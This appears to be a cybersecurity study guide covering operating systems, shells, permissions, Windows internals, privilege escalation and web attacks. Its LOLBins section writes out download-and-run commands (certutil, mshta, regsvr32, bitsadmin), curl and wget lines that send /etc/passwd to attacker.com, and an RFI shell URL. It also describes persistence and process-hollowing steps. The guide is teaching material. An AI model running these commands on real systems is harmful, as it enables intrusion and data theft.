# 🖥️ PART 3 — OPERATING SYSTEMS, SHELLS & SYSTEM INTERNALS

---

## SECTION 1: OPERATING SYSTEM FUNDAMENTALS

### What Is an Operating System (OS)?

An **Operating System** is software that manages hardware resources and provides services to applications, acting as an intermediary between users and hardware.

**Common Operating Systems:**

- Windows (Microsoft)
- Linux (Open-source)
- macOS (Apple)
- Android (Linux-based mobile OS)

**Core Responsibilities of an Operating System:**

- **Process Management:** Creating, scheduling, and terminating processes
- **Memory Management:** Allocating and protecting memory for applications
- **File Systems:** Organizing and storing data on storage devices
- **Hardware Control:** Managing devices like disks, networks, and peripherals
- **Security Enforcement:** Implementing access controls and authentication

---

### What Is a Kernel?

The **kernel** is the core of an operating system that runs in privileged mode and directly manages hardware resources.

**Key Characteristics:**

- Runs with the highest privilege level (kernel mode)
- Has direct access to hardware
- Provides core services to all applications
- Protected from direct user access

**Analogy for Understanding Kernels:**

Imagine a car's engine (kernel) is the same across different car manufacturers. What changes is the overall car design (the distribution). Linux kernel can power Ubuntu, Debian, RedHat, and Arch Linux—each distribution adds different tools, package managers, and configurations on top of the same kernel.

---

### What Are the Different Types of Kernels?

| Kernel Type | Definition                                  | Characteristics | Example           |
|-------------|---------------------------------------------|-----------------|-------------------|
| **Monolithic** | All core services in kernel space          | Faster, larger attack surface | Linux             |
| **Microkernel** | Minimal kernel, services in user space     | More stable, slower | Minix              |
| **Hybrid**     | Combines monolithic and microkernel       | Best of both worlds | Windows NT        |
| **Exokernel**  | Minimal abstraction; library OS approach   | Efficient resource use | Research systems |
| **Nanokernel** | Extremely small; mainly for embedded      | Minimal overhead | Embedded systems |

---

### What Is the Difference Between User Mode and Kernel Mode?

| Mode           | Description                                    | Risk Level | Capabilities          |
|----------------|------------------------------------------------|-----------|------------------------|
| **User Mode** | Applications run with limited privileges      | Safer     | Cannot access hardware directly |
| **Kernel Mode** | Operating system core with full access       | Critical | Direct hardware access |

**Security Implication:** A vulnerability in kernel mode provides complete system compromise; user mode vulnerabilities have limited scope.

---

## SECTION 2: PROCESSES & THREADS

### What Is a Process?

A **process** is a running instance of a program with its own memory space, resources, and execution context.

**Key Characteristics:**

- Has its own isolated memory space
- Cannot directly access another process's memory
- Has a Process Identifier (PID)
- Owns file descriptors and system resources

---

### What Is a Thread?

A **thread** is a smaller unit of execution within a process that shares the same memory space as the process.

**Comparison of Processes and Threads:**

| Aspect          | Process                           | Thread                               |
|-----------------|-----------------------------------|--------------------------------------|
| **Definition**  | Running program instance          | Execution unit within a process    |
| **Memory**      | Own isolated memory space         | Shared with other threads           |
| **Speed**       | Slower to create                  | Faster to create                    |
| **Example**     | Chrome browser application        | Each browser tab                    |
| **Communication** | Inter-process communication (IPC) needed | Direct memory access             |

---

### What Is Context Switching?

**Context switching** is the process where the operating system pauses one process/thread and saves its state, then resumes another process.

**Security Relevance:** Race conditions can occur when the timing of context switches causes unexpected interactions between processes.

---

## SECTION 3: MEMORY MANAGEMENT

### What Is Virtual Memory?

**Virtual memory** provides each process with its own isolated memory address space, even though they share the same physical memory.

**Benefits:**

- Isolates processes from each other
- Allows programs to use more memory than physically available
- Enables memory protection and access control
- Simplifies memory allocation for programmers

---

### What Is the Difference Between the Stack and the Heap?

| Memory Area | Purpose                              | Allocation | Speed | Scope              |
|-------------|--------------------------------------|-----------|--------|-------------------|
| **Stack**  | Function calls and local variables  | Automatic | Fast  | Function scope    |
| **Heap**   | Dynamically allocated memory       | Manual    | Slower | Program scope     |

**Security Implication:** Buffer overflows targeting the stack can overwrite return addresses and hijack program control flow.

---

### What Is Buffer Overflow Exploitation?

**Buffer overflow** occurs when data is written beyond the boundaries of an allocated buffer, overwriting adjacent memory.

**Memory Architecture (Typical x86):**

```
High Memory Addresses ─ Kernel Space
      [Stack]  ← Grows downward
      [Shared Libraries]
      [Heap]   ← Grows upward
      [BSS - Uninitialized Data]
      [Data - Initialized Global Data]
      [Text - Program Code]
Low Memory Addresses
```

**Stack Frame Layout:**

```
[Previous Stack Frame]
[Return Address]      ← Primary target for overwrite
[Saved Frame Pointer]
[Local Variables]     ← Buffer location
[Function Arguments]
```

---

### What Are Stack-Based Buffer Overflow Protection Mechanisms?

| Protection         | How It Works                                   | Bypass Technique           |
|-------------------|------------------------------------------------|---------------------------|
| **Data Execution Prevention (DEP)** | Marks memory regions as non-executable | Return-Oriented Programming (ROP) |
| **Address Space Layout Randomization (ASLR)** | Randomizes memory addresses | Information leak; brute force; partial overwrite |
| **Stack Canaries** | Places random value before return address | Leak canary value         |
| **FORTIFY_SOURCE** | Compiler checks for buffer overflow          | Bypass with format strings |

---

### How Can ASLR Be Bypassed?

**Bypass Technique 1: Information Leak**

Leak an address from memory first, then calculate offsets to calculate actual addresses.

**Bypass Technique 2: Partial Overwrite**

Overwrite only the least significant bytes of an address to reach nearby code.

**Bypass Technique 3: Brute Force**

On 32-bit systems, repeatedly attempt exploitation until randomization aligns; feasible but unreliable.

**Bypass Technique 4: Non-ASLR Modules**

Use addresses from shared libraries or modules that don't have ASLR enabled.

---

### What Is Return-Oriented Programming (ROP)?

**ROP (Return-Oriented Programming)** chains together small "gadget" sequences (ending in RET instructions) to execute arbitrary code without needing an executable buffer.

**Process:**

1. Identify useful gadget sequences in executable code
2. Overflow buffer to control the stack
3. Chain gadgets together to perform desired actions
4. Each gadget ends with RET, jumping to the next gadget

---

### What Is Structured Exception Handler (SEH) Exploitation?

**SEH exploitation** targets the exception handling mechanism by overwriting SEH records to redirect execution.

**Attack Layout:**

```
[Buffer] [SEH Record] [Next SEH] [Shellcode]
                │           │
                │           └── Overwrite with JMP instructions
                └── Overwrite with POP POP RET address
```

---

### What Are Important Memory Concepts?

| Concept                                | Definition                                     |
|----------------------------------------|------------------------------------------------|
| **Memory Leak**                        | Allocated memory not released, causing exhaustion |
| **Paging**                             | Moving memory pages to disk (swap) when RAM is full |
| **Page Table**                         | Kernel structure mapping virtual to physical addresses |
| **Translation Lookaside Buffer (TLB)** | Cache for virtual-to-physical address translation |

---

### What Are Specialized Memory-Based Attacks?

| Attack Type           | Description                                      | Impact                          |
|-----------------------|--------------------------------------------------|---------------------------------|
| **TOCTOU**            | Race condition between checking and using a resource | Privilege escalation; bypass checks |
| **Double-Fetch**      | Kernel reads user data twice; data changes between reads | Information leak; privilege escalation |
| **Row Hammer**        | Repeatedly access DRAM row to flip bits in adjacent rows | Memory corruption; privilege escalation |
| **Meltdown**          | CPU speculative execution leaks kernel memory  | Read any memory location        |
| **Spectre**           | Speculative execution side-channel information leak | Read arbitrary memory          |
| **Cold Boot**         | Extract encryption keys from RAM by freezing memory | Break encryption               |
| **Van Eck Phreaking** | Eavesdrop on displays through electromagnetic emissions | Visual spying; data theft       |

---

## SECTION 4: SHELLS & COMMAND INTERPRETERS

### What Is a Shell?

A **shell** is a command interpreter that provides an interface for users to interact with the operating system through text commands.

**Common Unix/Linux Shells:**

| Shell | Release | Key Features                              |
|-------|---------|-------------------------------------------|
| **bash** (Bourne Again Shell) | 1989 | Most common; powerful scripting; history |
| **sh** (Bourne Shell) | 1977 | Original shell; minimal features         |
| **zsh** (Z Shell) | 1990 | Advanced bash alternative; better completion |
| **dash** (Debian Almquist Shell) | 1997 | Lightweight; POSIX compliant             |
| **ash** (Almquist Shell) | 1989 | BusyBox shell; minimal                   |
| **ksh** (Korn Shell) | 1983 | Advanced features; job control           |
| **tcsh** (Tenex C Shell) | 1983 | C-shell variant; better history          |

---

### What Are Important Shell Features?

| Feature                  | Description                                      |
|--------------------------|--------------------------------------------------|
| **Shebang (`#!`)**      | First line specifying script interpreter         |
| **Globbing**            | Wildcard expansion (`*.txt`, `?`, `[abc]`)       |
| **Here Documents**      | Multi-line input redirection (`<< EOF`)          |
| **Process Substitution** | Treat command output as file (`<(command)`)     |
| **Command Substitution** | Embed command output in command (`$(command)`)   |
| **Brace Expansion**     | Generate sequences (`{1..10}`, `{a,b,c}`)       |

---

### What Is the Difference Between TTY and PTY?

| Term | Full Name              | Definition                                      |
|------|------------------------|-------------------------------------------------|
| **TTY** | TeleTYpe              | Physical or virtual terminal device             |
| **PTY** | Pseudo-Terminal       | Virtual terminal for remote shells (SSH, etc.)  |

---

### What Are Common Terminal Emulators?

| Tool        | Description                              | Use Case                      |
|-------------|------------------------------------------|-------------------------------|
| **Tilix**   | Tiling terminal emulator                | Power users; split panes      |
| **Terminator** | Split terminal views                 | Multiple sessions at once     |
| **Kitty**   | GPU-accelerated terminal               | Speed; modern features        |
| **Win-KeX** | Kali Linux GUI in Windows Subsystem for Linux (WSL) | Windows security testing      |

---

## SECTION 5: STANDARD STREAMS & FILE DESCRIPTORS

### What Are Standard Streams?

Standard streams are the default input/output channels for processes in Unix-like systems.

**Standard Streams:**

| File Descriptor | Stream Name | Purpose                                 | Abbreviation |
|-----------------|-------------|----------------------------------------|--------------|
| **0**           | **stdin**   | Standard input (keyboard by default)   | STDIN        |
| **1**           | **stdout**  | Standard output (screen by default)    | STDOUT       |
| **2**           | **stderr**  | Standard error (screen by default)     | STDERR       |

**Example Redirections:**

```bash
# Redirect stdout to file
command > output.txt

# Redirect stderr to file
command 2> error.txt

# Redirect both stdout and stderr
command > output.txt 2> error.txt

# Redirect stderr to stdout
command 2>&1

# Discard error messages
command 2>/dev/null

# Redirect stdout to one file, stderr to another
command > success.txt 2> failure.txt
```

---

## SECTION 6: FILE PERMISSIONS & OWNERSHIP

### What Are Linux File Permissions?

Linux file permissions control who can read, write, and execute files. Permissions are divided into three categories: user, group, and others.

**Permission Notation:**

```
rwxrwxrwx
│││││││││
│││││││└─ Other: Execute
││││││└── Other: Write
│││││└─── Other: Read
││││└──── Group: Execute
│││└───── Group: Write
││└────── Group: Read
│└─────── User: Execute
└──────── User: Read

Each section (User | Group | Other) can be represented as:
  r (Read)    = 4
  w (Write)   = 2
  x (Execute) = 1
```

**Permission Examples:**

| Permission | Binary | Octal | Meaning                           |
|-----------|--------|-------|-----------------------------------|
| rwxrwxrwx | 111111111 | 777   | Full permissions for all          |
| rwxr-xr-x | 111101101 | 755   | User full; group and others read/execute |
| rw-r--r-- | 110100100 | 644   | User read/write; others read only |
| rw------- | 110000000 | 600   | User only read/write              |

---

### What Are Special Permissions?

| Permission | Octal | Full Name                    | Purpose                                      |
|-----------|-------|------------------------------|----------------------------------------------|
| **SUID** | 4000  | Set-User-ID on execution     | Execute as file owner, not executor          |
| **SGID** | 2000  | Set-Group-ID on execution    | Execute as group owner, not executor         |
| **Sticky Bit** | 1000  | Sticky Bit                   | Only owner can delete (for shared directories) |

**Examples:**

```bash
# Find files with SUID bit set (security risk)
find / -perm -4000

# Add SUID bit to file
chmod u+s file

# Add SUID in octal notation
chmod 4755 file

# SUID + rwxr-xr-x = 4755
# 4 (SUID) + 7 (rwx user) + 5 (r-x group) + 5 (r-x other)
```

---

### What Are Important File Permission Commands?

| Command | Purpose                                  | Example                    |
|---------|------------------------------------------|----------------------------|
| **chmod** | Change file permissions                 | `chmod 755 file`          |
| **chown** | Change file owner and/or group          | `chown user:group file`   |
| **chgrp** | Change group ownership                  | `chgrp group file`        |
| **touch** | Create empty file or update timestamp   | `touch newfile.txt`       |
| **rm**    | Delete file                             | `rm file.txt`             |

---

## SECTION 7: LINUX KERNEL & SYSTEM ARCHITECTURE

### What Is the Difference Between a Linux Kernel and a Linux Distribution?

**Linux Kernel** – The core engine:
- Version numbers like 5.x, 6.x (major.minor.patch)
- Controls hardware, memory, and processes
- Same kernel can power multiple distributions

**Linux Distribution** – Complete system with packaging:
- Ubuntu, Debian, RedHat, Arch all use the Linux kernel
- Each adds package managers, default software, system tools
- Different package formats (deb, rpm) and configurations

---

## SECTION 8: FILE SYSTEMS

### What Are Common Linux File Systems?

| File System | Characteristics                                    | Best For            |
|-------------|---------------------------------------------------|--------------------|
| **ext4**    | Standard Linux filesystem; journaling; stable    | General purpose    |
| **ext3**    | Earlier version; journaling                      | Legacy systems     |
| **ext2**    | Original Linux filesystem; no journaling         | Obsolete           |
| **XFS**     | High-performance; handles large files well      | Large files; servers |
| **Btrfs**   | Copy-on-write; snapshots; subvolumes            | Advanced features  |
| **ZFS**     | Advanced; built-in RAID; checksums             | Data integrity     |
| **ReiserFS** | Efficient for small files; deprecated           | Historical         |
| **tmpfs**   | RAM-based; extremely fast; temporary            | /tmp, shared memory |

---

### What Is the "Everything Is a File" Philosophy?

Linux treats almost everything as a file, including:

- **Device Files:** `/dev/sda` represents a hard drive
- **Process Information:** `/proc/1234/` contains process details
- **Network Connections:** Appear as file-like objects
- **System Configuration:** Stored in text files in `/etc`

**Why This Matters for Security:** The same commands work on all file types, but this also means files can be manipulated in unexpected ways. Security tools and attackers alike use this principle to access unusual "files."

---

### What Is the Linux File System Hierarchy?

| Directory | Purpose                                          |
|-----------|--------------------------------------------------|
| **/**     | Root directory; contains everything             |
| **/bin**  | Essential user binaries (ls, cp, cat, bash)    |
| **/boot** | Bootloader and kernel image                     |
| **/dev**  | Device files (hard drives, terminals, null)    |
| **/etc**  | System configuration files (text-based)        |
| **/home** | User home directories                          |
| **/lib**  | Essential shared libraries                     |
| **/mnt**  | Temporary mount points                         |
| **/opt**  | Optional or third-party software               |
| **/proc** | Virtual filesystem with kernel and process info |
| **/root** | Root user's home directory                     |
| **/sbin** | Essential system binaries (fdisk, init)        |
| **/srv**  | Service-specific data (web servers, FTP)       |
| **/sys**  | Kernel system filesystem interface             |
| **/tmp**  | Temporary files (often cleared on reboot)      |
| **/usr**  | User System Resources (most user programs)    |
| **/var**  | Variable data (logs, caches, databases)        |

---

### What Are Important Configuration Files?

| File | Purpose                                        | Editable By     |
|------|------------------------------------------------|-----------------|
| **/etc/passwd** | User account information (no passwords) | Root only      |
| **/etc/shadow** | Password hashes and aging (root only)  | Root only      |
| **/etc/group**  | Group definitions and memberships      | Root only      |
| **/etc/sudoers** | Sudo privileges and permissions        | visudo only    |
| **/etc/hosts**  | Static hostname-to-IP mappings         | Root only      |

---

### What Are Dotfiles and Why Are They Important?

**Dotfiles** are files and directories prefixed with a dot (`.`), which makes them hidden in normal listings.

**Characteristics:**

- Hidden from standard `ls` output (use `ls -a` to see)
- Typically contain configuration data (`.bashrc`, `.ssh/`, `.config/`)
- Reduce clutter by hiding non-critical files
- Security risk: Attackers hide tools and backdoors as dotfiles

---

### What Is the /dev/shm Directory?

**/dev/shm** is a shared memory filesystem stored in RAM rather than on disk.

**Characteristics:**

- Extremely fast (RAM-based)
- Does not persist after reboot
- Useful for temporary data and IPC (Inter-Process Communication)
- Security consideration: Contents visible to all users (unless permissions restrict)

---

## SECTION 9: PROCESS MANAGEMENT & SCHEDULING

### What Are Common Process Management Commands?

| Command   | Purpose                                        | Example         |
|-----------|------------------------------------------------|-----------------|
| **ps aux** | List all running processes with details       | `ps aux`        |
| **top**    | Real-time process monitoring                  | `top`           |
| **htop**   | Enhanced version of top with colors          | `htop`          |
| **kill**   | Send signal to process (terminate)           | `kill 1234`     |
| **systemctl** | Manage system services                      | `systemctl status ssh` |

---

### What Is Cron and How Does It Work?

**Cron** is a time-based job scheduler that runs tasks at specified intervals.

**Crontab Format:**

```
minute  hour  day  month  weekday  command
  0     0     *      *       *     /path/to/script.sh
```

| Field   | Range | Special Characters | Example          |
|---------|-------|-------------------|------------------|
| Minute  | 0-59  | `*`, `,`, `-`, `/` | `0` = hourly start |
| Hour    | 0-23  | `*`, `,`, `-`, `/` | `*` = every hour |
| Day     | 1-31  | `*`, `,`, `-`, `/` | `*/2` = every 2 days |
| Month   | 1-12  | `*`, `,`, `-`, `/` | `1` = January   |
| Weekday | 0-6   | `*`, `,`, `-`, `/` | `0` = Sunday    |

**Cron Examples:**

```bash
# Every minute
* * * * * command

# Every hour at minute 0
0 * * * * command

# Daily at midnight
0 0 * * * command

# Weekly on Sunday at midnight
0 0 * * 0 command

# Monthly on the 1st at midnight
0 0 1 * * command
```

---

### What Is the at Command?

The **at** command schedules one-time tasks for future execution.

**Examples:**

```bash
# Schedule task for 1:00 AM
at 1:00am

# Schedule task for 1 hour from now
at now + 1 hour

# List scheduled jobs
atq

# Remove job #1
atrm 1
```

---

### What Are Systemd Timers?

**Systemd timers** are modern replacements for cron in systems using systemd.

**Commands:**

```bash
# List all timers
systemctl list-timers
```

---

## SECTION 10: SYSTEM INFORMATION COMMANDS

### What Commands Show System Information?

| Command     | Information Provided                           |
|-------------|------------------------------------------------|
| **uname -a** | Kernel name, release, version, hardware       |
| **lscpu**    | CPU cores, frequencies, architecture          |
| **lsblk**    | Disk and partition layout                     |
| **df -h**    | Disk usage by filesystem (human-readable)     |
| **free -h**  | RAM usage (human-readable)                    |
| **uptime**   | System uptime and load average                |
| **hostname** | Device/computer name                          |
| **whoami**   | Current user                                   |

---

## SECTION 11: IMPORTANT LINUX COMMANDS

### What Are Essential Linux Commands?

| Command        | Purpose                                  | Example              |
|----------------|------------------------------------------|----------------------|
| **ls -lah**    | List files with full details             | `ls -lah /home`      |
| **pwd**        | Print working directory                  | `pwd`                |
| **cd**         | Change directory                         | `cd /tmp`            |
| **cp / mv**    | Copy / move files                        | `cp file1 file2`     |
| **mkdir / rmdir** | Create / remove directories            | `mkdir newdir`       |
| **cat**        | Display file contents                    | `cat file.txt`       |
| **nano / vim** | Edit files                               | `nano config.txt`    |
| **grep**       | Search for patterns in files             | `grep "password" file` |
| **diff**       | Compare two files                        | `diff file1 file2`   |
| **find**       | Search for files                         | `find / -name "*.txt"` |
| **tar**        | Archive files                            | `tar -czf backup.tar.gz /home` |
| **zip / unzip** | Compress / decompress ZIP files         | `zip -r archive.zip folder` |
| **man**        | Display manual pages                     | `man ls`             |
| **apropos**    | Search manual page descriptions          | `apropos password`   |
| **whatis**     | One-line command description             | `whatis ls`          |

---

### What Are Less Common but Useful Commands?

| Command | Purpose                                      |
|---------|----------------------------------------------|
| **watch** | Execute command repeatedly at intervals    |
| **tee**   | Read from stdin; write to stdout and files |
| **xargs** | Build command lines from stdin             |
| **awk**   | Pattern scanning and text processing       |
| **cut**   | Extract columns from text                  |
| **tr**    | Translate or delete characters             |
| **column** | Format output in columnar format          |
| **sed**   | Stream editor for text transformation      |

---

## SECTION 12: CHROOT & CONTAINERIZATION

### What Is chroot?

**chroot** (change root) changes the root directory for a process, effectively isolating it from the rest of the filesystem.

**Use Cases:**

- Sandboxing environments
- Recovering broken systems that won't boot
- Pre-installation environments during system setup
- Jailed environments for security

**Security Note:** chroot is NOT a strong security boundary and can be escaped by privileged processes.

---

## SECTION 13: WINDOWS SYSTEM INTERNALS

### What Are Dynamic Link Libraries (DLLs)?

**DLL (Dynamic Link Library)** are shared libraries in Windows that contain code and resources used by multiple programs.

**Characteristics:**

- Loaded at runtime (dynamically)
- Shared across multiple applications
- Reduce program size and memory usage
- Have `.dll` file extension

---

### What Is the DLL Search Order?

Windows searches for DLLs in the following order:

```
1. Directory of the application
2. System directory (C:\Windows\System32)
3. 16-bit system directory (C:\Windows\System)
4. Windows directory (C:\Windows)
5. Current directory
6. PATH environment variable directories
```

**DLL Hijacking Attack:** Attacker places malicious DLL earlier in the search order to intercept legitimate DLL loads.

---

### What Is DLL Injection?

**DLL injection** is a technique where an attacker loads a malicious DLL into a legitimate process's address space.

**DLL Injection Methods:**

| Method | Description                                    | Detection Difficulty |
|--------|------------------------------------------------|----------------------|
| **Standard Injection** | Uses LoadLibrary API call                | Easy to detect       |
| **Reflective DLL Injection** | Maps DLL into memory without LoadLibrary | Hard to detect       |
| **Process Hollowing** | Replaces process code with malicious code | Very hard to detect  |

**Reflective DLL Injection** is more advanced because it:
- Avoids LoadLibrary call
- Maps DLL directly into memory
- Used by Meterpreter payloads
- Harder to detect with standard monitoring

---

### What Is Process Hollowing?

**Process hollowing** replaces the code of a legitimate process with malicious code.

**Attack Steps:**

1. Create target process in suspended state
2. Unmap the original executable image
3. Allocate memory at same address as original
4. Write malicious code to allocated memory
5. Set entry point to malicious code
6. Resume process (runs malicious code)

---

### What Is Certificate Handling?

**pvkimprt** is a tool for importing private keys and certificates:

```batch
pvkimprt -pfx cert.spc key.pvk output.pfx
```

**DependencyWalker** shows DLL dependencies for Windows executables:
- Useful for identifying DLL hijacking opportunities
- Shows missing dependencies
- Helps understand program imports

---

## SECTION 14: WINDOWS PROCESSES & TOOLS

### What Are Common Windows Process Tools?

| Tool            | Purpose                                      |
|-----------------|----------------------------------------------|
| **Task Manager** | View running processes and resources         |
| **Process Hacker** | Advanced process viewer with monitoring     |
| **Procmon**     | Monitor file system and registry activity    |
| **dnSpy**       | .NET assembly reverse engineering            |
| **dotPeek**     | .NET decompiler and browser                  |

---

### What Are Advanced Windows & Penetration Testing Tools?

| Tool                    | Purpose                                          |
|-------------------------|--------------------------------------------------|
| **Proxy Workbench**     | Manual HTTP proxy testing and traffic interception |
| **Sparta**              | Network infrastructure penetration testing       |
| **Covenant**            | .NET command and control (C2) framework         |
| **Donut**               | Position-independent shellcode generation       |
| **SysInternals Suite**  | Windows administration and security diagnostics |
| **API Monitor**         | Monitor Windows Application Programming Interface (API) calls |

---

### What Is LSASS?

**LSASS (Local Security Authority Subsystem Service)** is a Windows process that handles login credentials and security policies.

**Security Implications:**

- Stores login credentials in memory
- Target of credential dumping attacks
- Mimikatz extracts hashes from LSASS
- Protecting LSASS is critical for system security

**Related Commands:**

```batch
# List stored credentials
cmdkey /list

# Save credentials for later use
runas /savecred /user:admin cmd
```

---

### What Are Windows Living Off the Land Binaries (LOLBins)?

**LOLBins (Living Off the Land Binaries)** are legitimate Windows utilities that attackers abuse to perform malicious actions without uploading external tools.

| LOLBin    | Abuse Method                                | Example Use             |
|-----------|---------------------------------------------|-------------------------|
| **certutil** | Download files from internet              | `certutil -urlcache -f http://attacker.com/file.exe file.exe` |
| **mshta**  | Execute remote scripts (HTA)                | `mshta http://attacker.com/script.hta` |
| **regsvr32** | Execute DLL scripts                        | `regsvr32 /s /n /u /i:http://attacker.com/payload.sct scrobj.dll` |
| **bitsadmin** | Download files                            | `bitsadmin /transfer job http://attacker.com/file.exe C:\file.exe` |
| **PowerShell** | Execute obfuscated code                  | `powershell -enc [base64_payload]` |

**Linux Equivalents:**

```bash
# curl for data exfiltration
curl https://attacker.com/data -d @/etc/passwd

# wget for file download and data sending
wget --post-file=/etc/passwd https://attacker.com/
```

---

### What Is Process Dumping?

**Process dumping** extracts memory contents of a running process for offline analysis.

**Security Implications:**

- Can extract passwords and sensitive data from memory
- Windows Task Manager can create dump files
- LSASS dumps can contain credential hashes
- Used in forensic analysis and incident response

---

## SECTION 15: PERSISTENCE MECHANISMS

### What Are Common Persistence Techniques?

| Mechanism              | Operating System | Method                                    |
|------------------------|------------------|-------------------------------------------|
| **Cron Jobs**          | Linux            | Scheduled backdoor reconnection           |
| **.bashrc Backdoor**   | Linux            | Auto-execute code on shell startup        |
| **Windows Services**   | Windows          | Malicious service persists across reboots |
| **Startup Folders**    | Windows          | Execute on user login                     |
| **Scheduled Tasks**    | Windows          | Scheduled malware execution               |

---

### What Are Common Stealth Persistence Techniques?

| Technique | Description                                      |
|-----------|--------------------------------------------------|
| **Dotfile Hiding** | Hide backdoor in dotfiles (`.bashrc`, `.ssh/`)  |
| **Cron Obfuscation** | Encoded cron entries in crontab                |
| **.bashrc Injection** | Add commands to shell startup script            |
| **Firewall Rule Addition** | Windows firewall rule for command control   |

---

## SECTION 16: PRIVILEGE ESCALATION

### What Is Privilege Escalation?

**Privilege escalation** is the process of gaining higher privileges than currently held, typically from user to administrator/root.

**Two Types:**

| Type      | From    | To      | Goal                                    |
|-----------|---------|---------|----------------------------------------|
| **Vertical** | User    | Root/Admin | More privileges within same system      |
| **Horizontal** | User A  | User B  | Access another user's resources        |

---

### What Are Common Linux Privilege Escalation Vectors?

| Vector                | Description                                   | Tool            |
|-----------------------|-----------------------------------------------|-----------------|
| **SUID Binaries**     | Executables with SUID bit set                 | `find`, `GTFOBins` |
| **Sudo Misconfiguration** | Improperly configured sudo permissions        | `sudo -l`       |
| **Kernel Exploit**    | Vulnerabilities in kernel                     | Exploit code    |
| **Weak File Permissions** | World-writable scripts run by root           | `find`          |
| **www-data Privileges** | Web server user with excessive permissions   | PHP payloads    |

---

### What Are Common Windows Privilege Escalation Vectors?

| Vector                  | Description                                    | Tool      |
|-------------------------|------------------------------------------------|-----------|
| **AlwaysInstallElevated** | Windows Installer runs with SYSTEM privileges | WinPEAS   |
| **Weak Service Permissions** | Services with write permissions to users      | accesschk |
| **Unquoted Service Paths** | Service paths without quotes; DLL hijacking   | WinPEAS   |
| **Token Impersonation** | Assume another user's token                    | Potato exploits |

---

### What Are Useful Privilege Escalation Tools?

| Tool        | Operating System | Purpose                                  |
|-------------|------------------|------------------------------------------|
| **linpeas** | Linux            | Automated privilege escalation enumeration |
| **WinPEAS** | Windows          | Automated Windows privilege escalation    |
| **GTFOBins** | Linux            | Database of SUID/sudo misconfiguration    |
| **PEASS-ng** | Linux/Windows    | Privilege escalation awesome scripts     |

---

## SECTION 17: VIRTUALIZATION CONCEPTS

### What Are Network Modes in Virtual Machines?

| Mode           | Description                                    | Use Case                        |
|----------------|------------------------------------------------|--------------------------------|
| **NAT**        | VM shares host IP address                     | Simple networking              |
| **Bridged**    | VM appears as separate device on network      | Full network access            |
| **Host-Only**  | VM isolated to host; no external access       | Testing; sandboxing            |
| **Internal Network** | VM-to-VM communication only               | Private network testing        |

---

### What Is Required for Hardware Virtualization?

**Hardware virtualization** requires CPU-level support, enabled in BIOS/UEFI:

- **Intel:** VT-x (Virtualization Technology)
- **AMD:** AMD-V (AMD Virtualization)

Must be enabled in BIOS for VirtualBox, VMware, or Hyper-V to function.

---

## SECTION 18: DATA STRUCTURES & ALGORITHMS

### Why Are Data Structures Important for Security?

| Data Structure | Purpose                                    | Security Relevance       |
|----------------|--------------------------------------------|-----------------------|
| **Hash Table** | Fast key-value lookup                      | Password hashing       |
| **Stack**      | LIFO (Last In, First Out) structure        | Function calls; buffers |
| **Queue**      | FIFO (First In, First Out) structure       | Task scheduling        |
| **Graph**      | Node and edge relationships                | Network topology       |
| **Tree**       | Hierarchical relationships                 | Directory structure    |
| **B-Tree/B+Tree** | Database indexing                       | Database lookups       |

---

### What Are Specialized Data Structures for Security?

| Structure        | Purpose                                      |
|------------------|----------------------------------------------|
| **Radix Tree**   | Efficient string storage and lookup         |
| **Cuckoo Hash**  | Hash table with guaranteed worst-case lookup |
| **Bloom Filter** | Probabilistic set membership testing        |
| **Rope**         | Efficient string concatenation              |

---

### What Are Remote File Inclusion (RFI) and Local File Inclusion (LFI) Vulnerabilities?

**RFI (Remote File Inclusion)** and **LFI (Local File Inclusion)** are file inclusion vulnerabilities in web applications.

**Remote File Inclusion (RFI):**
- Attacker includes a remote file (usually PHP)
- Example: `?page=http://attacker.com/shell.php`
- Requires `allow_url_include` enabled
- Results in arbitrary code execution

**Local File Inclusion (LFI):**
- Attacker includes a local file from the server
- Example: `?page=../../etc/passwd`
- Can read sensitive files (config, /etc/passwd)
- Can execute code via PHP wrappers

---

### What Are PHP Wrappers and How Are They Exploited?

**PHP Wrappers** allow manipulation of file streams in PHP.

**Common Wrappers:**

| Wrapper | Purpose | Security Risk |
|---------|---------|---------------|
| **php://** | Access PHP input/output streams | Read/write arbitrary data |
| **file://** | Access local filesystem | Read local files |
| **data://** | Embed data inline | Execute arbitrary code via base64 |
| **filter://** | Apply filters to streams | Read files via base64 encoding |
| **expect://** | Execute system commands | Arbitrary command execution |

**Example LFI via PHP filter:**
```
?page=php://filter/convert.base64-encode/resource=index.php
```

---

### What Is SMB-Based Exploitation with netexec?

**netexec** (formerly CrackMapExec) is a post-exploitation framework for enumerating and exploiting Windows/SMB networks.

**Capabilities:**

- **Credential Validation:** Test credentials across multiple systems
- **Lateral Movement:** Move between systems using compromised credentials
- **Command Execution:** Execute commands remotely
- **Credential Dumping:** Extract hashes and credentials
- **Share Enumeration:** List accessible network shares
- **Password Spraying:** Test common passwords across accounts

---

## SECTION 19A: ADVANCED PRIVILEGE ESCALATION TECHNIQUES

### What Is Malicious MSI File Creation?

**MSI (Microsoft Installer)** files can be abused for privilege escalation on systems with **AlwaysInstallElevated** policy enabled.

**Attack Process:**

1. Create malicious MSI package with payload
2. System allows MSI execution with elevated privileges
3. Payload executes as SYSTEM
4. Requires `AlwaysInstallElevated` GPO enabled (rare, but critical if present)

---

## SECTION 19B: ADVANCED SERIALIZATION & INJECTION ATTACKS

### What Is XML External Entity (XXE) Exploitation?

**XXE (XML External Entity)** attacks exploit XML parsers to read files, perform Server-Side Request Forgery (SSRF), or cause Denial of Service (DoS).

**XXE Attack Types:**

| Attack Type | Description | Impact |
|------------|-------------|--------|
| **XXE - File Read** | Read local files via external entity | Access sensitive configuration files |
| **XXE - SSRF** | Use external entity to access internal services | Port scanning; access internal APIs |
| **XXE - Blind Out-of-Band** | No direct output; use out-of-band channel | Data exfiltration via DNS/HTTP callbacks |
| **XXE - DoS** | Billion laughs attack; nested entities | Denial of Service through resource exhaustion |

---

### What Is Java Deserialization?

**Java Deserialization** vulnerabilities occur when untrusted data is deserialized, allowing arbitrary code execution.

**ysoserial Tool:** Generates Java deserialization payloads for exploitation.

---

### What Is Python Pickle Deserialization?

**Python Pickle** is a serialization format that can execute arbitrary code during deserialization.

**Risk:** Unpickling untrusted data executes code in the pickle payload.

---

### What Is PHP Object Injection?

**PHP Object Injection** exploits `$_GET`, `$_POST`, or `$_COOKIE` parameters that are deserialized without validation.

**Risk:** Attackers craft serialized objects that exploit PHP `__wakeup()` or `__destruct()` magic methods.

---

### What Are JavaScript Obfuscation & Attacks?

**JavaScript Obfuscation** techniques hide malicious code:

| Technique | Description | Example |
|-----------|-------------|---------|
| **JSFuck** | Encodes JavaScript using only 6 characters | `[]()!+` |
